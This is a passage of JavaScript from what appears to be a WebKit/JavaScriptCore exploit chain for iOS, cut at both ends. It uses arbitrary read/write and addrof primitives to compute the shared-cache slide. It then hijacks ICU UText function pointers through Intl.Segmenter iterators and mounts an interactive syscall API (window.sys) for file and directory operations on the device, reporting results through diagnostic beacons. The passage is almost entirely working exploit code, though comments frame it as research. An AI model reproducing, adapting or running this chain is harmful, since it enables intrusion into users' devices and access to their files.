        return { bi: biRaw, u: biRaw + 0x88n, magic: f, pf: rq(biRaw + 0xc0n),
                 via: tag + "e" };
      }
      fc = pm(f);
      if (readOk(fc, biRaw)) {
        m = rq(f);
        if (isMagic(m)) {
          return { bi: biRaw, u: f, magic: m, pf: rq(f + 0x38n), via: tag + "p" };
        }
      }
      return null;
    }
    var c1 = cellOf(it1), c2 = cellOf(it2),
        cs = cellOf(g1), cs2 = cellOf(g2);
    cageOf(c1); cageOf(c2); cageOf(cs); cageOf(cs2);
    cageOf(XA); cageOf(HB); cageOf(Tb);
    /* the first field of each cell: +0x10 is the measured RBBI slot; the two
       neighbours a layout change could have moved it to are read by the scan
       never by the fast path. */
    var b1 = (c1 == null) ? null : rq(c1 + 0x10n),
        b2 = (c2 == null) ? null : rq(c2 + 0x10n),
        bs = (cs == null) ? null : rq(cs + 0x10n),
        bs2 = (cs2 == null) ? null : rq(cs2 + 0x10n);
    cageOf(b1); cageOf(b2); cageOf(bs); cageOf(bs2);
    var u1 = (b1 == null) ? null : b1 + 0x88n,
        m1 = (u1 == null) ? null : rq(u1),
        p1 = (u1 == null) ? null : rq(u1 + 0x38n),
        us = (bs == null) ? null : bs + 0x88n,
        ms = (us == null) ? null : rq(us),
        ps = (us == null) ? null : rq(us + 0x38n),
        u2 = (b2 == null) ? null : b2 + 0x88n,
        m2 = (u2 == null) ? null : rq(u2),
        p2 = (u2 == null) ? null : rq(u2 + 0x38n);
    /* the four layouts, in preference order; the first whose pFuncs is a
       plausible cache pointer wins, because that is the one that can propose
       an S at all (a layout with a magic but a non-cache +0x38 is reported,
       not used). */
    var LY = [layoutOf(b1, "i1"), layoutOf(bs, "s1"),
              layoutOf(b2, "i2"), layoutOf(bs2, "s2")],
        UT = null, UT2 = null, li;
    for (li = 0; li < 4; li++) {
      if (LY[li] != null && isPfPtr(LY[li].pf)) { UT = LY[li]; break; }
    }
    if (UT == null) {
      for (li = 0; li < 4; li++) if (LY[li] != null) { UT = LY[li]; break; }
    }
    UT2 = (LY[2] != null && isPfPtr(LY[2].pf)) ? LY[2]
        : ((LY[3] != null && isPfPtr(LY[3].pf)) ? LY[3] : (LY[2] || LY[3]));
    /* the UText/pFuncs pair the run uses.  Without a layout the direct
       embedded read is still used, exactly as before nc43a: it may be a real
       pFuncs on a build whose magic moved, and the gate below says so instead
       of guessing. */
    var pf = UT ? UT.pf : (isPfPtr(p1) ? p1 : null),
        pf2 = UT2 ? UT2.pf : null,
        u = UT ? UT.u : u1,
        magic = UT ? UT.magic : m1,
        ust = UT ? UT.via : "none";

    /* ---- 5. S_live: the per-boot dyld shared-cache slide -----------------
       On hardware the cache is mapped 16 KiB-aligned below maxSlide
       0x20000000, so the static slot VA is not the live slot and every target
       moves with it.  `pf` (the live UTextFuncs, in libicucore inside the
       cache) minus the table's static pf IS the slide; the table's own
       _stat64 slot then confirms it, which no wrong address can satisfy.

       Order matters (SubQ Savant #2):

         * the proposal comes from `pf` ALONE.  pf was read out of the live
           UText, so it is a heap value: no cache address is needed to propose,
           and `pf` must be a plausible, 8-aligned cache pointer before its low
           bits mean anything;
         * the table's *static* slot is never read.  On a slid boot that VA is
           not the slot, and a read64Any of an unmapped address is a fault no
           primitive can catch -- the nc38a `0x16a54000080` was exactly such a
           read (RESEARCH.md §1.6.1).  Only `slot + cS` is read,
           and only for a cS that is already a valid proposal
           (0 <= cS < SMAX, 16 KiB aligned);
         * the +-16 rung sweep is a *read surface*: each attempt is another
           slot+cS read, so it only runs for a proposal that is itself
           16 KiB-aligned.  A misaligned/absent pf proposes nothing and the
           glue stops at nc/noslide instead of sweeping blind. */
    var pfs = (TBL.pf != null) ? BigInt(TBL.pf.addr) : null,
        prop = null, Ssrc = "none", conf = null, m0 = null, d0 = null, k, cS, ci,
        pfm = isPfPtr(pf) ? 1 : 0,
        ntest = 0, tested = [], scR = 0, scU = [], scP = [], scO = [],
        KMAX = 128;
    if (pfm && pfs != null) {
      var pfx = pm(pf);
      prop = pfx - pfs;
      if (prop >= 0n && prop < SMAX && (prop & GRAIN) === 0n) { S = prop; Ssrc = "pf"; }
      else {
        /* nc66h: the static pfs table can be a few bytes off (nc75a Air:
           live pf 0x1eba8d820 vs pfs 0x1ea09c830 -> low14 mismatch 0xff0).
           Floor the delta to a 16 KiB multiple and let the bounded +-32 sweep
           below confirm the true slide on the table's own _stat64 slot. */
        prop = (prop > 0n) ? ((prop / 0x4000n) * 0x4000n) : null;
        if (prop != null && prop >= SMAX) prop = null;
        if (prop != null) Ssrc = "pf?";
      }
    }
    var probeRaw = null, probeWant = null;
    function slotAt(x) {
      var v = null, a = TBL.stat64.slot + x, kk, base;
      /* nc66l: use the retarget reader (preallocated RIDX strings, no
         window/ISLOT large-index path) so a 0x1e... cache address cannot be
         refused by the page's sparse slot-string cache.  As in rawR, element k
         rides on butterfly a-8k so the qword AT a is the one returned. */
      for (kk = 0; kk < 4; kk++) {
        base = (kk === 0) ? a : (a - 8n * BigInt(kk));
        if (base < 0n) break;
        v = rawK(base, kk);
        if (v !== null) break;
      }
      if (x === prop) { probeRaw = (v === null) ? null : (v & M);
                        probeWant = TBL.stat64.target + x; }
      return (v != null && (v & M) === (TBL.stat64.target + x)) ? v : null;
    }
    function tried(pr) {
      var j;
      for (j = 0; j < tested.length; j++) if (tested[j] === pr) return 1;
      return 0;
    }
    /* ONE proposal, ONE [slot + prop] read.  Called with a 16 KiB-aligned
       prop in range only; the dedupe and KMAX keep the cache read surface
       finite across the proposal, the +-16 sweep and the scan. */
    function testS(pr, src) {
      var v;
      if (conf != null || pr == null || ntest >= KMAX || tried(pr)) return conf;
      if (pr < 0n || pr >= SMAX || (pr & GRAIN) !== 0n) return conf;
      tested.push(pr);
      ntest++;
      v = slotAt(pr);
      if (v != null) { S = pr; Ssrc = src; conf = v; }
      return conf;
    }
    if (Ssrc === "pf") { testS(prop, "pf"); if (conf == null) Ssrc = "pf?"; }
    if (conf == null && Ssrc === "pf?") {
      /* a static pf that is a few 16 KiB steps off (a build whose cache moved
         differently) still leaves S near the truth: sweep +-32 steps of it.
         prop is aligned and in range here by construction, so every cS this
         reads is a slot VA, never an arbitrary address. */
      testS(prop, "pfs?");
      for (k = 1; k <= 32 && conf == null; k++) {
        for (ci = 0; ci < 2 && conf == null; ci++) {
          cS = (ci === 0) ? (prop - 0x4000n * BigInt(k)) : (prop + 0x4000n * BigInt(k));
          if (cS < 0n || cS >= SMAX || (cS & GRAIN) !== 0n) continue;
          testS(cS, "pf" + (ci === 0 ? "-" : "+") + k);
        }
      }
    }

    /* ---- 5b. bounded scan: the UText at another offset, any pFuncs ------ 
       Last resort, only when no proposal above confirmed.  It reads:

         * the four cells addrof just returned (iterator and segments, for both
           Segmenters), +0x00..+0x38 -- inside each object;
         * every 8-aligned heap qword in those cells that passes readOk(), up
           to four objects, +0x00..+0x100 -- the RBBI and whatever a layout
           change put beside it.

       and looks for the two things that make a pFuncs readable at all: the ICU
       magic 0x345ad82c (a UText header; its +0x38 is a pFuncs candidate) and
       any qword in the shared-cache pFuncs band.  A candidate earns nothing by
       looking like a pointer: it is only ever tested as a *proposal*, with the
       one slot+prop read that no wrong address can satisfy.  The static slot
       VA is still never read, no prop is tested unless it is 16 KiB-aligned
       and in range, and the cache read surface is bounded by KMAX. */
    if (conf == null && pfs != null) {
      function scQ(x) { scR++; return rawR(x); }
      function addP(v, uAt) {
        var j2;
        if (!isPfPtr(v) || scP.length >= 32) return;
        for (j2 = 0; j2 < scP.length; j2++) {
          if (scP[j2] === v) {
            if (uAt != null && scU[j2] == null) scU[j2] = uAt;
            return;
          }
        }
        scP.push(v);
        scU.push(uAt);
      }
      function addO(v, from) {
        var j2;
        if (!readOk(v, from) || scO.length >= 4) return;
        for (j2 = 0; j2 < scO.length; j2++) if (scO[j2] === v) return;
        scO.push(v);
      }
      function scWin(base, span, collect) {
        var o, x, y;
        if (base == null) return;
        for (o = 0; o < span; o += 8) {
          x = base + BigInt(o);
          y = scQ(x);
          if (y == null) continue;
          if (isMagic(y)) addP(scQ(x + 0x38n), x);
          addP(y, null);
          if (collect) addO(y, base);
        }
      }
      scWin(c1, 0x40, 1); scWin(cs, 0x40, 1);
      scWin(c2, 0x40, 1); scWin(cs2, 0x40, 1);
      for (k = 0; k < scO.length; k++) scWin(scO[k], 0x100, 0);
      for (k = 0; k < scP.length && conf == null && ntest < KMAX; k++) {
        var scRaw = pm(scP[k]) - pfs;
        if (scRaw < 0n) continue;
        var scProp = (scRaw / 0x4000n) * 0x4000n;
        if (scProp >= SMAX) continue;
        var scHit = false;
        for (ci = 0; ci < 3 && !scHit; ci++) {
          cS = scProp + (ci === 0 ? 0n : (ci === 1 ? -0x4000n : 0x4000n));
          if (cS < 0n || cS >= SMAX) continue;
          if (testS(cS, "scan") != null) scHit = true;
        }
        if (!scHit) continue;
        if (conf != null) {
          /* the candidate IS the live pFuncs, proven by the slot: report it as
             the live pf, say where it came from, and drop the cross-check that
             only the two-chain path can satisfy. */
          pf = scP[k]; pf2 = null; pfm = 1;
          if (scU[k] != null && isMagic(rq(scU[k]))) { u = scU[k]; magic = rq(u); }
          ust = (scU[k] != null) ? "scan" : "scan/pf";
        }
      }
    }
    /* masked/want/d are the confirmation read itself now (the static slot is
       never touched): d = 0 is the only value a confirmed S can produce. */
    if (conf != null) m0 = conf & M;
    if (m0 != null) d0 = m0 - (TBL.stat64.target + S);
    /* Every step of the chain, so one roll says where it broke: c1/bi/u/mg/pf
       (iterator 1), cs/sb/su/smg/spf (segments 1), c2/bi2/u2/mg2/pf2
       (iterator 2), ut/ust/ux (the UText the run uses and which chain found
       it), cad/cnt/scr (candidates, proposals tested, scan reads). */
    bc("slide", "stat64 masked=" + hx(m0) + " want=" + hx(TBL.stat64.target + S) +
       " d=" + hx(d0) + " S=" + hx(S) + " src=" + Ssrc +
       " conf=" + (conf == null ? 0 : 1) + " pf=" + hx(pf) + " pfs=" + hx(pfs) +
       " prop=" + hx(prop) + " pfm=" + pfm +
       " pr=" + hx(probeRaw) + " prw=" + hx(probeWant) +
       " cok=" + ((c1 != null ? 1 : 0)) + ((cs != null ? 1 : 0)) +
                 ((c2 != null ? 1 : 0)) + ((cs2 != null ? 1 : 0)) +
       " c1=" + hx(c1) + " bi=" + hx(b1) + " u=" + hx(u1) + " mg=" + hx(m1) +
       " pf1=" + hx(p1) +
       " cs=" + hx(cs) + " sb=" + hx(bs) + " su=" + hx(us) + " smg=" + hx(ms) +
       " spf=" + hx(ps) +
       " c2=" + hx(c2) + " bi2=" + hx(b2) + " u2=" + hx(u2) + " mg2=" + hx(m2) +
       " pf2=" + hx(UT2 ? UT2.pf : p2) +
       " ut=" + hx(u) + " ust=" + ust + " ux=" + hx(magic) +
       " cad=" + scP.length + " cnt=" + ntest + " scr=" + scR);
    if (conf == null) return bail("noslide", "S=" + hx(S) + " src=" + Ssrc +
      " pf=" + hx(pf) + " ut=" + hx(u) + " ust=" + ust +
      " cnt=" + ntest + " scr=" + scR);

    /* ---- 6. the plumbing gates, on the slid addresses -------------------- */
    var tq = null, tm = null, stub = null, magok = 0, pe = 1;
    if (magic != null && (magic & 0xffffffffn) === 0x345ad82cn) magok = 1;
    /* `pe` still says whether the two UTexts agree, but a single
       confirmed one is enough: with pf2 unreadable (a layout this build does
       not have) the slot confirmation above is already the 39-bit proof, so
       requiring two copies would refuse a slide that is provably right. */
    pe = (pf2 == null) ? 1 : ((pf !== null && pf === pf2) ? 1 : 0);
    try { tq = R(TBL.geteuid.slot + S); } catch (e) {}
    if (tq != null) { tm = tq & M; try { stub = R(tm); } catch (e) {} }
    bc("glue", ["S=" + hx(S), "Tb=" + hx(Tb), "u=" + hx(u), "pf=" + hx(pf),
                "pe=" + pe, "m=" + magok, "ust=" + ust,
                "tm=" + hx(tm), "stub=" + hx(stub),
                "want=" + hx(TBL.geteuid.target + S), "src=" + Ssrc,
                "len=" + alen()].join(":"));
    if (!magok || pf == null || !pe) {
      return bail("gatemagic", "u=" + hx(u) + " ust=" + ust +
        " pf=" + hx(pf) + " m=" + magok + " pe=" + pe);
    }
    if (tm == null || stub == null || stub !== 0xd4001001d2800330n) {
      /* the slot is not the `mov x16,#0x19 ; svc #0x80` stub: refuse rather
         than arm a foreign callee (the rows would abort at their own gate
         anyway, but saying why is the measurement).  A null stub is a
         FAILURE, not a pass: an unreadable qword at the callee cannot be the
         stub we require (SubQ Savant #2), so `stub == null` fails closed. */
      return bail("gateeuid", "tm=" + hx(tm) + " stub=" + hx(stub));
    }
    /* every read above is either out-of-window (the retarget path) or needs no
       window at all, so the slide and the stub answers are already on the wire.
       The rows are different: they read heap addresses through the page's own
       closure, which is dead without the header.  Fail closed. */
    if (!w) return bail("nowin", "len=" + alen());

    window.__pg = { g: 1, S: S, Tb: Tb, T: T, pf: pf, ut: u, it1: it1, s1: s1,
                    TXT: TXT, h: heal, Ssrc: Ssrc, pfs: pfs };
    if (!mount()) return bail("noncx", "");
    try { mountSys(); } catch (e) { try { console.log("nc/sys " + e); } catch (x) {} }

    /* RESEARCH.md §3.3.3 P1.9: pre-reify the Intl statics BEFORE the rows --
       the first Segmenter/iterator/containing of a fresh heap materializes
       the ICU/JITThunks family (the RBBI rules cache, the static tables)
       MID-CHAIN, which is exactly the allocation noise the rows measure
       against (and a GC-quiet hazard).  One throwaway warm-up of the SAME
       three shapes every row uses; the result is dropped. */
    try {
      var r46g = new Intl.Segmenter("en", { granularity: "sentence" })
        .segment("a! a! a! a! a! a! a! a! ");
      var r46t = r46g[Symbol.iterator]();
      try { r46g.containing(0); } catch (x) {}
      try { r46t.next(); } catch (x) {}
      r46g = null; r46t = null;
    } catch (e) { try { console.log("nc/warm " + e); } catch (x) {} }

    /* RESEARCH.md §1.2.1: optional ?g1test=1 invoke probe runs BEFORE the row
       burst so it is not racing the ~500 s CPU cut; ?g1tmp= overrides the
       PluginKit tmp path when known. */
    var g1only = false;
    try {
      var g1qs = String((window.location && window.location.search) || "");
      if (/(?:^|[?&])g1test=1(?:&|$)/.test(g1qs)) {
        var g1opts = {};
        if (/(?:^|[?&])g1diag=1(?:&|$)/.test(g1qs)) g1opts.diag = true;
        var gsm = /(?:^|[?&])g1sel=([^&]*)/.exec(g1qs);
        if (gsm) { try { g1opts.sel = decodeURIComponent(gsm[1]); } catch (e0) {} }
        var gcm = /(?:^|[?&])g1copy=([^&]*)/.exec(g1qs);
        if (gcm) { try { g1opts.copy = decodeURIComponent(gcm[1]); } catch (e0) {} }
        g1only = /(?:^|[?&])g1only=1(?:&|$)/.test(g1qs);
        g1testLive(function (rt, rv) { bc("g1_" + rt, rv); }, g1opts);
      }
    } catch (eG) {
      try { bc("g1_err", String(eG && eG.message || eG)); } catch (eH) {}
    }

    if (!g1only) for (i = 0; i < ROWS.length; i++) {
      var tag = ROWS[i][0], r = null, err = null;
      /* the header is the rows' window: keep it, and stop rather than run a
         row against a window the verified ladder could not restore */
      if (!heal()) return bail("nowin", "row=" + i + " len=" + alen());
      ts = now();
      try { r = ROWS[i][1](); } catch (e) { err = String(e && e.message || e).slice(0, 140); }
      RT[i] = Math.round(now() - ts);
      p = err ? ("x:" + err) : ((r && r.v != null) ? r.v : (r == null ? "null" : r));
      RR[i] = p;                                  /* evidence: same string */
      bc(tag, p);
    }

    /* ---- the same verdicts, as decimal, in one additive beacon -----------
       The row payloads above are the raw bits and stay byte-identical (the
       pwn/classifier contract).  This line is for a human reading the log:
       `rc4_op.fd=3`, `euid.ret=501`, the stat rows' size/birth/mtime.  It is
       built from the same row-metadata spec the panel uses, so it can only
       name a field the row has and read it the way the panel does; `bail()`
       sends the same line from a stop that happens after a row, so no path
       loses it. */
    /* nc126: optional readdir live probe inside the row burst (the eval
       channel races the ~500 s CPU cut; ?rdtest=1 runs P0->P1->P2 here,
       before the page restores).  Default (no query) changes nothing; it
       runs BEFORE nc/sum and nc/done so those summary beacons stay last. */
    try {
      var qs = String((window.location && window.location.search) || "");
      if (/(?:^|[?&])rdtest=1(?:&|$)/.test(qs)) {
        var ropts = {};
        var rm = /(?:^|[?&])rddir=([^&]*)/.exec(qs);
        if (rm) { try { ropts.dir = decodeURIComponent(rm[1]); } catch (e0) {} }
        readdirLive(function (rt, rv) { bc("rd_" + rt, rv); }, ropts);
      }
      if (/(?:^|[?&])sftest=1(?:&|$)/.test(qs)) {
        var sopts = {};
        var sm = /(?:^|[?&])sftmp=([^&]*)/.exec(qs);
        if (sm) { try { sopts.tmp = decodeURIComponent(sm[1]); } catch (e3) {} }
        sftestLive(function (rt, rv) { bc("sf_" + rt, rv); }, sopts);
      }
      /* nc128: RESEARCH.md _umask/mkdir-mode + RESEARCH.md _symlink probe (?oe16=1) */
      if (/(?:^|[?&])oe16=1(?:&|$)/.test(qs)) {
        var oopts = {};
        var om = /(?:^|[?&])oe16tmp=([^&]*)/.exec(qs);
        if (om) { try { oopts.tmp = decodeURIComponent(om[1]); } catch (e4) {} }
        oe16Live(function (rt, rv) { bc("oe16_" + rt, rv); }, oopts);
      }

    } catch (e1) {
      try { bc("rd_err", String(e1 && e1.message || e1)); } catch (e2) {}
    }
    s = sumline();
    if (s) bc("sum", s);
    bc("done", ROWS.length);
  }

  /* The hooks call this, synchronously, inside the /pl/arr call (or, late,
     inside /pl/restored).  It runs the rows and NOTHING else: no DOM, no
     <style>, no layout.  The panel is queued here and built in its own task
     after the landing (queueUI/showUI below), so the row run and the page's
     restore keep their exact statement order (SubQ advisory #2 item 2). */
  function runOnce(late) {
    var boom = null;
    t0 = now();
    try { runRows(!!late); } catch (e) { boom = e; }
    t1 = now();
    BOOM = boom;
    try { queueUI(); } catch (e) {}
    if (boom) throw boom;
  }

  /* One row by index, for the Inspector on a live gate: `__nc.runRow(0)` runs
     the read-only slot row only (it plants nothing and fires nothing).
     After /pl/restored the page's butterfly is Barr again, so a row that
     heals (any i > 0, and __nc.run()) would retarget XA-8 and leave
     V.butterfly = XA -- Barr destroyed.  Those refuse by default; the escape
     hatch is one explicit flag in the Inspector, `window.__ncUnsafe = true`
     (a reload resets it).  SubQ advisory #2 item 5. */
  function runRow(i) {
    if (!window.__pg || !window.__pg.g) return "no-gate";
    if (!(i >= 0 && i < ROWS.length)) return "no-row";
    if (restored && i > 0 && window.__ncUnsafe !== true) {
      return "refused: the page restored (V.butterfly=Barr); runRow(0) is the " +
             "safe read-only probe -- set window.__ncUnsafe=true for a live " +
             "re-plant, and reload afterwards";
    }
    try { return ROWS[i][1](); } catch (e) { return "x:" + String(e && e.message || e); }
  }
  function run() {
    if (restored && window.__ncUnsafe !== true) {
      return "refused: landed (V.butterfly=Barr); runRow(0) is safe, or set " +
             "window.__ncUnsafe=true for a full re-run and reload afterwards";
    }
    return runOnce(false);
  }

  /* the harness command of the vPhone pwn, inlined: it mounts window.NCX, which
     every row's ALIAS binds.  It reads window.__rr at mount time, so runOnce
     sets that first and the smoke test/inspector can mount on its own. */
  function mount() {
    __HARNESS__;
    return !!window.NCX;
  }

  /* ---- nc124: the interactive syscall API (window.sys) -------------------
     Callable from the WebInspector or the eval socket on the HELD page
     (post-install, post-restore).  Every call re-plants the proven row
     shape on a FRESH Segmenter iterator (site N fires in one bounded
     burst -- the a! fill measured 27-28 on both machines), triggers, and
     reads back through JS ELEMENTS (C[k]/T2[k] ARE the qwords at h+8k/
     B+8k -- no IndexingHeader needed; the same fix as the stat rows).
     No heal: write64Any's P2 retarget is coherent post-restore and
     nothing here touches XA-8 (runRow(i>0)'s refusal is about the ROWS'
     heal, which would destroy Barr).  Every call is fail-safe ({e:...}),
     nothing spins; destructive ops are guarded to the PluginKit container
     tmp.  window.sys.help() lists the calls; window.NCSYS aliases it. */
  function mountSys() {
    if (window.sys) return true;
    var R = window.__rr, W = window.write64Any, A = window.addrof;
    if (typeof R !== "function" || typeof W !== "function" ||
        typeof A !== "function" || !window.NCX || !window.__pg ||
        window.__pg.g !== 1) return false;
    var X = window.NCX, pg = window.__pg;
    var S = pg.S, Q = pg.Tb, T = pg.T, pf = pg.pf, M = 0x7fffffffffn;
    var SYS_TAB = TBL.sys || {}, SQ = {}, BAD = [], MEASURED = {};
    /* RESEARCH.md §1.4.1: the __jsc_ops/invoke cells (a separate table: the
       window.sys slot census above stays the libc rung set).  JGQ caches
       the gated slot qwords; nothing is read at mount -- each call (and
       status()/jscGate()) re-gates live. */
    var JSC_TAB = TBL.jsc || {}, JGQ = {};
    var V = X.V, bits = X.bits, mkf = X.f;
    /* P1.9: the same pre-reify warm-up the row loop does -- the API can be
       mounted long after the rows (the eval-socket hold), so warm here too
       (a no-op when the statics are already materialized) */
    try {
      var r47g = new Intl.Segmenter("en", { granularity: "sentence" })
        .segment("a! a! a! a! a! a! a! a! ");
      var r47t = r47g[Symbol.iterator]();
      try { r47g.containing(0); } catch (x) {}
      try { r47t.next(); } catch (x) {}
      r47g = null; r47t = null;
    } catch (e) {}
    var V = X.V, bits = X.bits, mkf = X.f;
    for (var k0 in SYS_TAB) {
      var d0 = SYS_TAB[k0];
      var q0 = R(BigInt(d0.slot) + S);
      if (d0.target == null) {
        /* nc127: a cell whose target delta is unmeasured (libsystem_notify):
           exact static slot + live masked read, gated on a canonical 4-byte
           aligned shared-cache text address.  Fail closed; never call a
           wild/unmapped slot.  The measured target is reported by gate(). */
        var m0 = (q0 == null) ? null : (q0 & M);
        if (m0 != null && m0 >= 0x180000000n && m0 < 0x4000000000n &&
            (m0 & 3n) === 0n) { SQ[k0] = q0; MEASURED[k0] = m0; }
        else BAD.push(k0);
      } else if (q0 != null && (q0 & M) === (BigInt(d0.target) + S)) SQ[k0] = q0;
      else BAD.push(k0);
    }
    var C = X.mk(1024), h = R(A(C) + 8n);
    var T2 = X.mk(24), B = R(A(T2) + 8n);
    /* fd OWNERSHIP (RESEARCH.md §4.4.2 2.11): close/lseek/read/write refuse
       descriptors this API did not open (the renderer's own fds are never
       touched).  probe/open register theirs.  The map is shared on window so
       a live re-mount / copied-method overlay (e.g. dup copied from a fresh
       closure onto an older sys) still agrees on ownership: descriptors are
       a per-renderer resource, not per-closure. */
    var OWNED = window.__ncOwnedFds || (window.__ncOwnedFds = {});
    var DIRS = {}, nextDir = 1;      /* forged-_dirdesc directory handles */
    var tmpRoot = null;              /* 2.13: recorded by getcwd (TMPRE only) */
    if (!h || !B || (B & 7n) !== 0n) return false;
    var XS = (function () { var s = ""; for (var i = 0; i < 200; i++) s += "a! "; return s; })();
    var nl = R(pf + 0x18n) || 0n;
    var ABF = 0x61002000210061n,           /* the a! fill: the 27-28 burst */
        SENT = 0x5a5a5a5a5a5a5a5an,        /* the stat-buffer sentinel */
        MAGIC = 0x345ad82cn,
        NIL_ARM = 0xC000000000000000n,     /* the site-A arm (-2.0) */
        UT_NIL = 0x0001000000000000n,
        UT_CHUNK = 0x8000000100000000n;
    var TMPRE = /^\/private\/var\/mobile\/Containers\/Data\/PluginKitPlugin\/[0-9A-Fa-f-]{36}\/tmp(\/|$)/;
    /* guard() (RESEARCH.md §4.4.2 2.9): the prefix regex alone let `..` escape
       the tmp, allowed rmdir of the tmp ROOT itself, and accepted an
       embedded NUL (the guarded path differing from the used one). */
    function guard(p) {
      p = String(p);
      if (p.indexOf("\0") >= 0) return false;      /* the path/kernel split */
      if (!TMPRE.test(p)) return false;
      var parts = p.split("/");
      for (var i = 0; i < parts.length; i++)
        if (parts[i] === "." || parts[i] === "..") return false;
      /* the tmp ROOT itself is not a destructive target (rmdir would
         remove the container's tmp): require a non-empty remainder */
      var root = p.replace(/\/+$$/, "").replace(/\/[^\/]+$/, "");
      if (!/^\/private\/var\/mobile\/Containers\/Data\/PluginKitPlugin\/[0-9A-Fa-f-]{36}\/tmp$/.test(root) &&
          !TMPRE.test(root)) return false;
      return p.replace(/\/+$/, "") !== root.replace(/\/+$/, "") ||
             TMPRE.test(p.replace(/\/+$/, "").replace(/\/[^\/]+$/, "") + "/");
    }
    var PVT_Q = SQ.pivot, STAT_Q = SQ._stat64, FSTAT_Q = SQ._fstat64;

    function encU8(s) {
      var out = [], i, c, t = String(s);
      for (i = 0; i < t.length && out.length < 512; i++) {
        c = t.codePointAt(i);
        if (c > 0xffff) i++;
        if (c < 0x80) out.push(c);
        else if (c < 0x800) out.push(0xc0 | (c >> 6), 0x80 | (c & 63));
        else if (c < 0x10000) out.push(0xe0 | (c >> 12), 0x80 | ((c >> 6) & 63), 0x80 | (c & 63));
        else out.push(0xf0 | (c >> 18), 0x80 | ((c >> 12) & 63), 0x80 | ((c >> 6) & 63), 0x80 | (c & 63));
      }
      return out;
    }
    function qwOf(b, off) {          /* bytes -> the little-endian qword */
      var q = 0n, i;
      for (i = 0; i < 8; i++) q |= BigInt(b[off + i] || 0) << BigInt(8 * i);
      return q;
    }
    function stageQ(b, idx) {        /* bytes -> [[C index, qword]] pairs */
      /* the NUL terminator is part of the contract (the kernel reads the
         path to NUL): a length that is already a multiple of 8 still gets
         one extra zero qword */
      var out = [], k, n = b.length + (b.length % 8 === 0 ? 8 : 0);
      for (k = 0; k < n; k += 8) out.push([idx + k / 8, qwOf(b, k)]);
      return out;
    }
    function applyQ(pairs) {         /* the pairs -> the C element writes */
      for (var i = 0; i < pairs.length; i++) C[pairs[i][0]] = mkf(pairs[i][1]);
      return 1;
    }
    function headTail(b) {           /* the <=15-byte site-N header pair */
      var head = qwOf(b, 0), tail;
      tail = (b.length > 8) ? qwOf(b, 8) : 0x100n;   /* the terminator rule */
      return [head, tail];
    }
    function el(ii) { return (typeof T2[ii] === "number") ? bits(T2[ii]) : null; }
    function isoOf(sec) { try { return X.iso(BigInt(sec)); } catch (e) { return null; } }
    function decodeStat() {
      var q = [], i;
      for (i = 0; i < 18; i++) q.push(el(i));
      var chg = 0;
      for (i = 0; i < 18; i++) if (q[i] != null && q[i] !== SENT) chg = 1;
      if (!chg) return null;         /* the sentinel survived: absent/failed */
      /* the null guards (RESEARCH.md §4.4.2 2.12): a null q[0] shifted threw a
         TypeError (the verdict was lost); a null timespec decoded
         Number(null)=0 = 19700101T000000Z */
      var q0 = q[0] != null ? q[0] : 0n;
      var mode = (q0 >> 32n) & 0xffffn;
      return {
        chg: 1,
        mode: "0o" + mode.toString(8), modeHex: "0x" + mode.toString(16),
        nlink: Number((q0 >> 48n) & 0xffffn),
        ino: q[1] != null ? "0x" + q[1].toString(16) : null,
        uid: q[2] != null ? Number(q[2] & 0xffffffffn) : null,
        gid: q[2] != null ? Number(q[2] >> 32n) : null,
        mtime: q[6] != null ? Number(q[6]) : null,
        ctime: q[8] != null ? Number(q[8]) : null,
        birth: q[10] != null ? Number(q[10]) : null,
        size: q[12] != null ? Number(q[12]) : null,
        mtimeIso: q[6] != null ? isoOf(Number(q[6])) : null,
        birthIso: q[10] != null ? isoOf(Number(q[10])) : null
      };
    }
    /* a fresh iterator + the R2-safe table fill + the base UText plant.
       ORDER (RESEARCH.md §4.4.2 2.1): the chunk FILL happens FIRST, then the
       caller's `prep` hook writes its sentinels/staged data, then the
       UText plant -- the old order (fill after the caller's writes) wiped
       every pre-plant C write: getcwd's zeroing, read/hosts sentinels,
       write's staged bytes. */
    function fresh(fill, prep) {
      var g = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var t = g[Symbol.iterator]();
      var u = (R(A(t) + 0x10n) || 0n) + 0x88n;
      if ((R(u) & 0xffffffffn) !== MAGIC) return null;
      var i, tq;
      for (i = 0; i < 14; i++) {
        tq = R(pf + 8n * BigInt(i));
        if (!tq) tq = nl;            /* the R2-benign nativeLength */
        if (!V(Q + 8n * BigInt(i), tq)) return null;
      }
      if (fill != null) C.fill(mkf(fill));
      if (prep) prep();              /* the caller's sentinels/staging */
      if (!V(u + 0x18n, UT_NIL) || !V(u + 0x20n, 1n) ||
          !V(u + 0x28n, UT_CHUNK) || !V(u + 0x30n, h) ||
          !V(u + 0x38n, Q) || !V(u + 0x70n, 1n)) return null;
      return { t: t, u: u };
    }
    function siteN() {               /* T[4] = the callee, verified */
      var q = SQ[this.fn];
      if (!q) return false;
      T[4] = mkf(q);
      return R(Q + 0x20n) === q;
    }
    /* the pivot shape: site N -> pivot -> fn(x0, x1, 1).  One burst.
       x1 === 0n: write64Any silently DROPS a zero store (the +0.0 double,
       prims 77-79) and V's readback then fails -- the caller must pass a
       semantically-equivalent NONZERO x1 (open: O_CLOEXEC) or the call is
       unreachable.  pivot refuses x1=0 EXPLICITLY (fail closed, with the
       fix note) instead of a silent {e:'x1'} on device. */
    function pivot(fn, x0, x1, fill, prep) {
      if (!SQ[fn]) return { e: "slot:" + fn };
      if (x1 === 0n || x1 === 0) return { e: "x1zero",
          note: "write64Any drops a zero store: pass a nonzero-equivalent " +
                "x1 (open: O_CLOEXEC 0x1000000) or use a row that reads " +
                "the return instead" };
      var f = fresh(fill == null ? ABF : fill, prep);
      if (!f) return { e: "plant" };
      var q = SQ[fn];
      T[4] = mkf(PVT_Q);
      if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
      var c = R(f.u + 0x28n) & 0xffffffffn;
      if (!V(f.u + 0x10n, x1)) return { e: "x1" };    /* x1 first (the grow) */
      if (!V(f.u + 0x00n, q)) return { e: "fn" };
      if (!V(f.u + 0x08n, x0)) return { e: "x0" };
      var xe = "";
      try { f.t.next(); } catch (x) { xe = String(x && x.message || x).slice(0, 80); }
      return { u: f.u, n: Number((R(f.u + 0x28n) & 0xffffffffn) - c), xe: xe };
    }
    /* the direct shape: site N -> fn(&ut, x1, 1); the path in the header */
    function direct(fn, path, x1, fill, prep) {
      if (!SQ[fn]) return { e: "slot:" + fn };
      var b = encU8(path);
      if (b.length > 15) return { e: "len" };
      if (x1 === 0n || x1 === 0) return { e: "x1zero",
          note: "write64Any drops a zero store (see pivot)" };
